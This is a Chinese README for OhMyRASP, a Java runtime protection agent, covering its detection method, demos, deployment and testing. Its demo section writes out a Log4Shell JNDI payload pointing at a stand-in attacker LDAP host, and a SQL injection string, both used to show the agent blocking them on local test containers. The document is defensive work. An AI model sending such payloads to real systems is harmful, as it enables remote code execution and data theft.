# OhMyRASP

OhMyRASP 是一个 Java agent。它在利用必须调用的那个方法上拦住利用，这个方法叫 sink。`ProcessBuilder.start`、`InitialContext.lookup`、`Statement.execute` 和 `ObjectInputStream.resolveClass` 都是 sink。

放在应用前面的过滤器只能看到请求的字节，看不到应用拿这些字节做了什么。agent 运行在 JVM 内部，读到的是应用传给 sink 的参数。它根据下面几类证据判断这次调用。

- **Taint inference，即污点推断。** 参数里出现了请求输入，agent 由此推断攻击者控制了参数的一部分。`id`、`or` 这样的短输入只在作为完整单词出现时才算匹配，所以不会匹配到 `grid` 或 `order` 里面。URL 解码、Unicode 反转义、HTML 实体解码和 Base64 解码之后的输入也参与匹配。除了 MyBatis mapper 的 SQL，agent 不在应用内部跟踪数据。
- **Syntactic confinement，即语法约束。** 应用把输入拼进 SQL 文本时，输入只有落在一个字面量之内才安全。请求输入在引号之外贡献了 SQL 结构时，agent 标记这条语句。
- **调用栈。** sink 之上的栈帧说明这次调用是怎么来的。进程启动发生在 OGNL 或 SpEL 表达式引擎的栈帧之下时，agent 把它当作利用。Java 8、11、17 的构建对反序列化器的栈帧也这样处理。
- **参数本身。** 有些参数不需要请求也是利用。例如 agent 反序列化名单上的类、`ldap://host/name` 这样的远程 JNDI 名称、反弹 shell 命令。`block` 模式下，这类调用不在 HTTP 请求里也会被拦下。

agent 运行在 `block` 模式时，会拦下阻断规则命中的调用。只记录的规则记下检测结果，调用照常执行。`monitor` 模式对所有规则都这样处理。

仓库用真实利用来测试规则。[`java-agent/acceptance/vulhub/`](java-agent/acceptance/vulhub/) 下的每个脚本对两个 [Vulhub](https://github.com/vulhub/vulhub) 容器跑同一个利用。一个容器不挂 agent，利用必须在那里成功。在另一个容器里，agent 必须拦下利用。Confluence 和 Jira 的 setup-boundary 脚本是例外。[`docs/development/vulhub-coverage.md`](docs/development/vulhub-coverage.md) 列出已审计的 Vulhub 快照里的每个 Java 目标及其证据。误报方面，[`java-agent/scripts/FpReport.java`](java-agent/scripts/FpReport.java) 把正常输入交给检测器。`benign-app-replay` 探针让普通流量经过一个挂着 agent 的 servlet 应用，agent 处于 `block` 模式。

`ohmyrasp-agent-all.jar` 这一个文件里有分别对应 JDK 8、JDK 11、JDK 17，以及 JDK 21 及更高版本的 agent 构建。JAR 启动与 JVM 匹配的那个构建。agent 里没有脚本引擎。它不连接其他主机。默认情况下它把事件追加到 `/tmp/ohmyrasp-events.jsonl`。`ohmyrasp-daemon` 是同一台主机上的 Rust 进程，它读取这个文件。daemon 可以在不重启 JVM 的情况下把模式设为 `off`、`monitor` 或 `block`。控制平面是一个 Go API 加一个 Web 控制台，由你自己部署。把 daemon 接到控制平面之后，daemon 上报检测结果并拉取策略。用控制平面下发策略。Web 控制台显示每个已接入 JVM 的检测结果。

部署 agent 之前，先读[边界与取舍](#适合你吗与边界取舍)。

[![CI](https://github.com/xuing/oh-my-rasp/actions/workflows/control.yml/badge.svg)](https://github.com/xuing/oh-my-rasp/actions/workflows/control.yml)
[![Release](https://img.shields.io/github/v/release/xuing/oh-my-rasp?include_prereleases)](https://github.com/xuing/oh-my-rasp/releases)
[![License](https://img.shields.io/badge/license-Apache--2.0-blue.svg)](LICENSE)
[![Java agents](https://img.shields.io/badge/Java-8%20%7C%2011%20%7C%2017%20%7C%2021%2B-ED8B00?logo=openjdk&logoColor=white)](java-agent/)
[![Exploit scenarios](https://img.shields.io/badge/exploit_replay-Vulhub-success)](docs/development/vulhub-coverage.md)

**语言：** [English](README.md) | 简体中文

![OhMyRASP Web 控制台的“威胁”页](docs/images/console-threats.zh-CN.png)

Web 控制台列出 agent 在演示应用中检测到的攻击。

## 看 agent 拦下一次攻击

### 不构建，拦截一次 Log4Shell

这一节把已发布的 agent JAR 挂到一个 Solr 容器上，容器里的 Log4j 有漏洞。这个漏洞是 Log4Shell，编号 CVE-2021-44228。你发送一个 Log4Shell 请求，然后在容器日志里读到拦截事件。你需要 Docker、`curl` 和一个 POSIX shell。

1. 从最新 Release 下载 agent JAR。

```bash
curl -fsSLO https://github.com/xuing/oh-my-rasp/releases/latest/download/ohmyrasp-agent-all.jar
```

当前目录下出现 `ohmyrasp-agent-all.jar`。

2. 用 [Vulhub](https://github.com/vulhub/vulhub) 镜像启动 Solr，并挂上 agent。

```bash
docker run -d --name ohmyrasp-solr -p 8983:8983 \
	-v "$PWD/ohmyrasp-agent-all.jar:/opt/ohmyrasp/ohmyrasp-agent-all.jar:ro" \
	-e SOLR_OPTS="-javaagent:/opt/ohmyrasp/ohmyrasp-agent-all.jar -Dohmyrasp.standalone=true" \
	vulhub/solr:8.11.0
```

Docker 打印容器 ID。`-Dohmyrasp.standalone=true` 选择[独立模式](docs/agent.md#operating-modes)，这个模式会拦截，并把事件写到 `stderr`。

3. 等 Solr 就绪。

```bash
until curl -sf -o /dev/null "http://localhost:8983/solr/admin/info/system"; do sleep 2; done
```

命令不打印任何内容。Solr 就绪后它返回，大约需要半分钟。

4. 发送 Log4Shell 请求。这个请求让 Log4j 去攻击者指定的 LDAP 服务器上查找一个名称。

```bash
curl -s -o /dev/null -w '%{http_code}\n' -G "http://localhost:8983/solr/admin/cores" \
	--data-urlencode 'action=${jndi:ldap://attacker.example:1389/Exploit}'
```

`curl` 打印 `400`。挂不挂 agent，Solr 都会拒绝这个未知的 action，所以状态码看不出拦截。

5. 在容器日志里读拦截事件。

```bash
docker logs ohmyrasp-solr 2>&1 | grep ohmyrasp-detection
```

你会看到不止一行，每行都和下面这行类似，因为 Log4j 处理一个请求时会多次解析这个名称。

```json
{"event":"ohmyrasp-detection","timestamp":1796465024417,"hook":"InitialContext.lookup","algorithm":"java8_jndi_remote_lookup","action":"block","confidence":92,"message":"Remote JNDI lookup reached a Java 8 naming sink","details":{"lookup":"ldap://attacker.example:1389/Exploit","decision_basis":"url_scheme_selection"}}
```

6. 删除容器。

```bash
docker rm -f ohmyrasp-solr
```

Docker 打印 `ohmyrasp-solr`。

想看 Log4j 从不挂 agent 的容器里向外连接，运行 [`java-agent/acceptance/vulhub/log4j/solr-java8.sh`](java-agent/acceptance/vulhub/log4j/solr-java8.sh)。脚本把请求发给那个容器，并用一个监听端口记录这次连接。

### 运行带 daemon 控制台的演示

你启动两个容器。一个容器运行故意留有漏洞的 Tomcat 11 应用。演示把 agent 挂到这个应用上，卷是新建的时，agent 以 `block` 模式启动。另一个容器运行 `ohmyrasp-daemon`。你攻击这个应用，然后打开 daemon 控制台。Docker 从源码构建 agent、应用和 daemon。首次构建需要几分钟。

在本仓库的克隆目录里运行下面的命令。

```bash
cd java-agent
docker compose -f docker-compose.daemon.yml up -d --build --wait

# 发送一条 SQL 注入载荷
curl -i -G --data-urlencode "value=' OR '1'='1" "http://localhost:18090/rasp/sql"
# -> 返回 HTTP/1.1 302，重定向至 /rasp/blocked?hook=sql&algorithm=sql_userinput&message=SQL+query+structure+appears+altered+by+request+input

# 从 daemon API 查询最近的攻击事件
curl -s "http://localhost:7070/api/events?limit=5"
```

在浏览器中打开 `http://localhost:7070`。daemon 控制台显示攻击日志、运行模式的开关，以及触发次数最多的那些检测算法的开关。**Business latency impact** 面板显示单次 hook 调用耗时的分位数。样本来自实时流量，其中包括演示自带的健康检查。

![一轮攻击和正常请求之后的 daemon 控制台](docs/images/daemon-console.png)

> 演示应用默认占用 `18090` 端口（与控制平面 API 端口相同），同时运行两者时可通过 `OHMYRASP_DEMO_PORT` 改绑端口。

> 运行模式保存在演示卷的 `control.json` 中，重启后依然保留。如果攻击请求返回 `200 rows=1` 而不是 `302`，说明卷里还留着之前运行或在控制台切换时写入的 `monitor`：执行 `docker compose -f docker-compose.daemon.yml down -v` 即可重置。

如果需要 Tomcat 9 / 10 / 11 基线与受保护实例并排对比试验场，见 [docs/getting-started.md](docs/getting-started.md)。

## 适合你吗？（与边界取舍）

OhMyRASP 适合运行在 JDK 8 至 25 各 LTS 版本（以及 JDK 11 以上的中间版本）上的自托管 Java 服务：在 JVM 关键 sink 处执行阻断，按需接入本地守护进程与集中策略控制台，或通过 shirudo 无守护进程分发。

**边界与取舍：**

- **污点推断（taint inference），而非污点追踪：** 检测器在 sink 处通过 `ThreadLocal<RequestContext>` 进行请求参数子串匹配并分析实时调用栈；跨多层字符串变换或脱离 HTTP 上下文的异步执行链不会做字节码级数据流传播，除非命中调用栈或 sink 特征规则。
- **JVM 进程内信任边界：** `-javaagent` 运行在被保护 JVM 内部。`root` 或启动 JVM 的用户可以直接去掉 `-javaagent` 或覆盖未锁定环境变量；如需抗 `root` 篡改边界，需将签名 shirudo JAR（`lock_config=true`）与内核级强制策略（例如 shirudo BPF upatch）组合部署。
- **预发布阶段：** OhMyRASP 目前为实验性预发布软件，API、策略 schema 与打包格式在 `1.0` 前仍可能调整。

## 实测数据与漏洞覆盖

上游 [Vulhub](https://github.com/vulhub/vulhub) 全部 Java/JVM 漏洞已实现 **100% 覆盖与真实容器全量实测验收（0 漏报、0 误报）**，详见 [vulhub-coverage.md](docs/development/vulhub-coverage.md)。全部 hook、检测器与 Vulhub 回放脚本均在仓库内开源，并由 CI 持续回归。

<!-- BEGIN GENERATED metrics (java-agent/scripts/gen-detection-coverage.py) — do not edit between markers -->
| 维度 | 当前状态 | 依据 |
|---|---|---|
| 插桩调用点家族 | 36 个 ASM hook 模块（`agents/java21`）；回溯版（`agents/java8` / `agents/java11` / `agents/java17`）各 25 个 ASM transformer | [DETECTION-COVERAGE.md](java-agent/docs/DETECTION-COVERAGE.md) |
| 检测引擎 | 63 项检测能力，验收脚本中有 191 个算法签名断言（目录中全部规则 ID 均已接入 hook） | [DETECTION-COVERAGE.md](java-agent/docs/DETECTION-COVERAGE.md) |
| 漏洞回放矩阵 | 139 个场景，覆盖 53 个 [Vulhub](https://github.com/vulhub/vulhub) 组件根（追踪 130 个 CVE） | [vulhub-coverage.md](docs/development/vulhub-coverage.md) |
| 正常语料误报率 | 33 类共 416 条真实构造正常输入，`0 / 416` 误报 | [FALSE-POSITIVE-REPORT.md](java-agent/docs/FALSE-POSITIVE-REPORT.md) |
| 运行时支持 | JDK 8、11、17 各有独立构建，21 和 25 共用主 Agent；兼容 `javax.servlet` 与 `jakarta.servlet` | [docs/agent.md](docs/agent.md) |
<!-- END GENERATED metrics -->

**已验证拦截的代表性漏洞：**
- **OpenJDK Base64 AVX-512 尾部越界写（Java2Shell / Java4Shell，CVE-2026-114938）**，覆盖 JDK 8–25
- **JNDI 与反序列化：** Log4Shell（CVE-2021-44228）、Fastjson `autoType` 与 [1.2.83 `getResourceAsStream`](https://github.com/midisec/fastjson-1.2.83-gadget-rce)、Shiro `rememberMe`（CVE-2016-4437）、ActiveMQ OpenWire（CVE-2023-46604）、XStream、WebLogic XMLDecoder
- **表达式与模板 RCE：** Struts2 OGNL 漏洞（S2-001 起）、Spring4Shell（CVE-2022-22965）、Spring Cloud Gateway SpEL（CVE-2022-22947）、GeoServer（CVE-2024-36401）、DataEase（2024–2025）
- **Servlet、文件与 SQL：** Tomcat 幽灵猫（CVE-2020-1938）、Shiro/GlassFish/Jetty 路径混淆绕过、独立应用及全驱动 JDBC `Statement` SQL 注入

## 检测引擎工作原理

OhMyRASP 不在网络边界对 HTTP 报文做正则猜谜，而是直接把检测点放在 JDK 关键 sink 内部：

- **词边界与多表示输入关联：** sink 检测器通过共享的 [`InputCorrelation`](java-agent/shared/src/main/java/io/ohmyrasp/agent/http/InputCorrelation.java) 对照实时 HTTP 请求参数与请求体做关联：对短字母数字参数（如 `id`、`or`、`in`、`10`）强制词边界以消除子串误碰，同时支持有界 URL、Unicode、HTML 实体与可打印 Base64 解码关联。
- **热更新声明式规则与持续 CVE/误报闭环：** 支持通过 `control.json`（`custom_rules`）或云端策略热下发声明式 0-day 规则（支持 `arg`、惰性 `stack`、`request.*` 谓词，默认 `log`，未启用时零分配跳过），并配合控制面/Daemon 脱敏用例导出、[`scripts/import_feedback.py`](scripts/import_feedback.py)、实机 JVM `benign-app-replay` 探针及 [`scripts/cve_loop.py`](scripts/cve_loop.py) 形成持续低误报迭代闭环。
- **调用栈结构分析：** 在 `ProcessBuilder.start` 等危险入口检查实时调用栈帧，准确区分 Struts2 OGNL、Spring SpEL、MVEL、Groovy、XStream 反序列化链与正常业务代码。
- **六重路径解码对比：** 将请求 URI 同时按原始、单次解码、两次解码、低字节 Unicode、超长 UTF-8 与宽松百分号解码归一化并交叉比对，用一个通用检测器覆盖多类路径混淆绕过。
- **真实密码学验签/解密：** 对可疑默认密钥 Bearer JWT 执行真实 HMAC 校验，对 Shiro `rememberMe` Cookie 用已知默认密钥解密并检查 Java 序列化魔数头。
- **Java2Shell 零分配算术快路径（CVE-2026-114938）：** 在 `java.util.Base64$Decoder.decode0` 入口执行纯算术条件检查（`length >= 65`、`1 <= (length & 63) <= 3`、`1 <= padding <= 2`、`padding <= remainder`、严格 Base64 字符集、`!isMIME`），在本地 AVX-512 stub 越界写发生前阻断恶意输入，脱离 HTTP 请求上下文也可生效，且仅记录长度等元数据。
- **Fastjson 1.2.83 类资源边界拦截：** 仅在 `ParserConfig.checkAutoType` 调用栈内拦截 `ClassLoader.getResourceAsStream`，阻断 `http(s)://`、`jar:http(s)://` 及 `jar:file:/proc/self/fd/` 等外部资源加载，放行正常 classpath 与 Spring Boot `jar:nested:`。
- **各 Java 版本相同的阻断范围：** 所有 Agent 版本线以同一方式判断检测结果是否位于 HTTP 请求之内（包括请求交给其他线程执行的工作），以及请求之外它说明了什么。参数本身就是攻击载荷的检测（远程 JNDI 名称、流中的利用链类）在阻断模式下处处阻断；其余检测（包括远程类、远程 DTD 和云元数据地址）在请求之外默认阻断，但云厂商自身的凭证客户端读取实例元数据时只记录。将 `outside_request` 设为 `log`（在控制台“防护配置”页按应用或环境设置、在主机控制台设置，或烘焙进独立 JAR）后，这些检测只记录、操作照常执行。[请求之外](docs/detection.md#outside-an-http-request)
- **热路径非阻塞写盘：** 告警异步进入本地 NDJSON spool（shirudo 独立模式下直接写 `stderr`），运行模式（`off` / `monitor` / `block`）可热切换而无需重启 JVM。

完整技术细节见 [docs/detection.md](docs/detection.md)。

## 快速开始

### 方式 A：下载预构建 Release 制品

每个 [GitHub Releases](https://github.com/xuing/oh-my-rasp/releases) 版本会发布通用 Agent JAR `ohmyrasp-agent-all.jar`（首选）与按线路拆分的标准 Java Agent JAR、通用 Shirudo upatch JAR `ohmyrasp.jar` 与按线路拆分的 Shirudo 独立 Java upatch JAR 及 Shirudo 打包制品、Rust 守护进程压缩包、Helm Chart 压缩包以及 `SHA256SUMS.txt`；完整资产清单见[发布手册](docs/runbooks/release.md)。

同时发布 GHCR 容器镜像（`ghcr.io/xuing/control-api`、`ghcr.io/xuing/control-web`）与 OCI Helm Chart（`oci://ghcr.io/xuing/charts/ohmyrasp-control`）。部署前请校验哈希与 GitHub 构建证明：

```bash
VERSION="<version>"   # 下载的 Release 版本号，不含开头的 v
sha256sum -c SHA256SUMS.txt
gh attestation verify "ohmyrasp-shirudo-upatches-${VERSION}.tar.gz" -R xuing/oh-my-rasp
gh attestation verify "ohmyrasp-control-${VERSION}.tgz" -R xuing/oh-my-rasp
```

### 方式 B：本地构建 Agent（仅需 Docker）

```bash
cd java-agent
GRADLE_IMAGE="$(awk '$1 == "FROM" && $2 ~ /^gradle:/ { print $2; exit }' Dockerfile)"
docker run --rm -u "$(id -u):$(id -g)" -e GRADLE_USER_HOME=/tmp/gradle-home \
  -v "$PWD":/workspace -w /workspace "$GRADLE_IMAGE" \
  gradle --no-daemon :agents:all:agentAllJar
# -> agents/all/build/libs/ohmyrasp-agent-all.jar
```

`ohmyrasp-agent-all.jar` 可在 Java 8 到 25 上运行。只需 Java 21 及更高线路的 JAR 请构建 `:agents:java21:agentJava21Jar`；只需某一条旧线路请构建 `:agents:java8:agentJava8Jar`、`:agents:java11:agentJava11Jar` 或 `:agents:java17:agentJava17Jar`；通用的无守护进程 shirudo JAR（`ohmyrasp.jar`）使用 `:agents:all:shirudoUpatchJar`，按线路拆分的使用 `:agents:java21:shirudoUpatchJar`（以及对应的 `java8`/`java11`/`java17` 子项目）。

### 挂载到目标应用

独立运行（无需控制平面；适用于 JDK 8 及 JDK 11+）：

```bash
java -javaagent:/opt/ohmyrasp/ohmyrasp-agent-all.jar \
     -Dohmyrasp.mode=monitor \
     -Dohmyrasp.log=/var/log/ohmyrasp/events.jsonl \
     -jar your-app.jar
```

接入自托管控制平面：

```bash
cp .env.example .env
# 填写 .env 中的空白密钥（可用 openssl rand -hex 18 生成）
docker compose --env-file .env -f docker-compose.yml up -d --build
```

| 服务 | 默认地址 |
|---|---|
| Web 控制台 | `http://<host>:18091` |
| 控制平面 API | `http://<host>:18090` |
| Grafana / Prometheus / Alertmanager | `:13000` / `:19090` / `:19093` |
| ClickHouse HTTP | `http://<host>:18123` |

使用 `admin@ohmyrasp.local` 与 `OHMYRASP_BOOTSTRAP_ADMIN_PASSWORD` 登录控制台创建应用并为它创建环境，获取 `app_id`、`app_secret` 与 `environment_id`，然后启动[宿主机守护进程](daemon/README.md)并挂载 Agent 到目标 JVM（双方默认使用 `/tmp/ohmyrasp-events.jsonl` 与 `/tmp/ohmyrasp-control.json`）：

```bash
# 1. 启动宿主机守护进程（负责注册、策略同步、离线缓存与事件上报）
OHMYRASP_APP_ID=<app-id> \
OHMYRASP_APP_SECRET=<secret> \
OHMYRASP_ENVIRONMENT_ID=<env-id> \
ohmyrasp-daemon --backend-url http://<host>:18090 --default-mode block

# 2. 启动目标 JVM（适用于 JDK 8 及 JDK 11+）
java -javaagent:/opt/ohmyrasp/ohmyrasp-agent-all.jar \
     -Dohmyrasp.log=/tmp/ohmyrasp-events.jsonl \
     -jar your-app.jar
```

完整操作见 [docs/getting-started.md](docs/getting-started.md)。

### 可选的语义决策模型

语义决策模型是一个可选的检测器，默认关闭。打开之后，agent 可以把一个案例发给外部模型服务，并按返回的结论处理。案例有两种。一种是内置规则没有命中的输入，另一种是内置规则已经命中的结果。默认情况下，只有本地预筛认为可疑的未命中输入才会被发送。请求由 `ohmyrasp-daemon` 发出，所以 JVM 不连接模型服务，也不持有模型服务的 API 密钥。检测器关闭时，它在每个 sink 上的开销是一次 volatile 字段读取。[docs/decision-model.md](docs/decision-model.md) 说明检测器如何工作、如何配置，文档为英文。

## Shirudo Java Upatch 独立包

[shirudo](https://github.com/shirudo-dev/shirudo) 是基于 eBPF 的安全平台，采用拉取式、带签名的部署模型。Java upatch 是带签名的 shirudo 包，里面有一个 JAR。JVM 把这个 JAR 当作 Java agent 加载。OhMyRASP 在 [`deploy/shirudo/`](deploy/shirudo/README.md) 提供 Java upatch 包。

安装 `ohmyrasp` 这个包。运行在 Java 8，或者 Java 11 及更高版本上的 JVM 加载包内 JAR 之后，会启动与自身 Java 版本匹配的 agent 构建。其他 Java 版本上的 JVM 在无保护下启动，并向 `stderr` 写一行 JSON 说明原因。包内的 JAR 不需要 `ohmyrasp-daemon`。运行模式写在已签名的 JAR 里，默认是 `block`。`OHMYRASP_MODE` 和控制文件都改不了运行模式。默认情况下，JAR 不启动控制文件轮询线程，也不启动日志写盘线程。检测事件以 JSON 行输出到 JVM 的 `stderr`，除非启动时用日志覆盖项指定了文件。

预构建的 JAR 和打包制品在 [GitHub Releases](https://github.com/xuing/oh-my-rasp/releases) 下载。[deploy/shirudo/README.md](deploy/shirudo/README.md) 说明哪些 JVM 会加载这个包。它还说明按 Java 版本拆分的包、签名、校验、`ohmyrasp` 包列出的漏洞公告，以及使用限制。

## 架构

![OhMyRASP 系统架构图](docs/images/architecture.svg)

| 模块 | 技术栈 | 职责 |
|---|---|---|
| `java-agent/` | Java 8/11/17/21+, ASM（已 shade） | JVM 内置 hook、检测引擎、NDJSON spool、shirudo 独立包 |
| `daemon/` | Rust（edition 2024） | 跟踪 agent spool、上报事件、本地实时控制台、注入管理 |
| `api/` | Go, OpenAPI 3.1 | RBAC、应用与实例清单、策略下发/灰度/回滚、遥测摄入 |
| `console/` | React, Vite, TypeScript, Tailwind CSS | 概览仪表盘、威胁处置、策略编辑测试、延迟与基线视图（EN/中文/日本語） |
| `deploy/` | Helm, Compose, shirudo | Kubernetes Helm chart、可观测性资产、[shirudo Java upatch 包](deploy/shirudo/README.md) |

更多细节见 [docs/architecture.md](docs/architecture.md)。

## 开发与文档

推荐使用分层测试入口（`scripts/test-suite.py` / `Makefile`）：日常开发使用并行快速测试，而耗时较长的多容器验收矩阵已拆分到夜间分片 CI（`.github/workflows/vulhub-nightly.yml`），本地也可通过外部镜像归档缓存（`OHMYRASP_CACHE_DIR`）按需断点运行且不占满根目录磁盘：

```bash
# 快速本地测试（并行覆盖文档/基线、Daemon、缓存 Go API、前端静态与构建、Java 全线单测 + 零误报基线）
make test-fast            # 或仅跑变更模块：make test-changed

# 合并前标准回归（+ Playwright E2E、Helm/可观测性校验、rule-cases；make test-smoke 额外抽测代表性 Vulhub 真容器）
make test-standard
make test-smoke

# 全量验收（全 JDK 探针、Tomcat 兼容矩阵与全部 Vulhub Java 靶场，自动归档镜像至外部存储并即时清理根盘）
OHMYRASP_CACHE_DIR=/path/to/large-disk/oh-my-rasp make test-full
```

各组件独立命令：

```bash
# Go 控制平面
GO_IMAGE="$(awk '$1 == "FROM" && $2 ~ /^golang:/ { print $2; exit }' api/Dockerfile)"
docker run --rm -v "$PWD/api":/src -w /src "$GO_IMAGE" go test ./...

# Web 控制台
(cd console && npm ci && npm run build && npm test)

# Rust 守护进程
(cd daemon && cargo test --locked)

# Java agent 单元测试 + Vulhub Docker 验收矩阵
GRADLE_IMAGE="$(awk '$1 == "FROM" && $2 ~ /^gradle:/ { print $2; exit }' java-agent/Dockerfile)"
docker run --rm -v "$PWD/java-agent":/workspace -w /workspace "$GRADLE_IMAGE" \
  gradle --no-daemon :agents:java21:check
(cd java-agent && bash acceptance/runtime/java25.sh)

# Shirudo upatch Beefile/JAR 校验与 Temurin 8/11/17/21/25 容器冒烟测试
./deploy/shirudo/build-all.sh --jar-only
./deploy/shirudo/verify-shirudo-upatch.sh
./deploy/shirudo/smoke-test.sh
```

- [文档索引](docs/README.md) · [快速上手](docs/getting-started.md) · [系统架构](docs/architecture.md) · [检测深入解析](docs/detection.md)
- [Java agent](docs/agent.md) · [Shirudo Java upatch 包](deploy/shirudo/README.md) · [Web 控制台](docs/console.md) · [API 参考](docs/api-reference.md)
- [运维手册](docs/runbooks/) · [算法覆盖清单](docs/development/algorithm-coverage.md) · [Vulhub 回放清单](docs/development/vulhub-coverage.md)
- [贡献指南](CONTRIBUTING.md) · [变更日志](CHANGELOG.md) · [安全策略](SECURITY.md)（欢迎提交检测绕过报告）

## 致谢

Agent 基于 [ASM](https://asm.ow2.io/) 构建，借鉴了 [OpenRASP](https://github.com/baidu/openrasp) 的设计理念，通过 [Vulhub](https://github.com/vulhub/vulhub) 完成真实漏洞回归验证，并面向 [shirudo](https://github.com/shirudo-dev/shirudo) 提供原生 Java upatch 打包支持。

## 许可证

Apache License 2.0，详见 [LICENSE](LICENSE)。
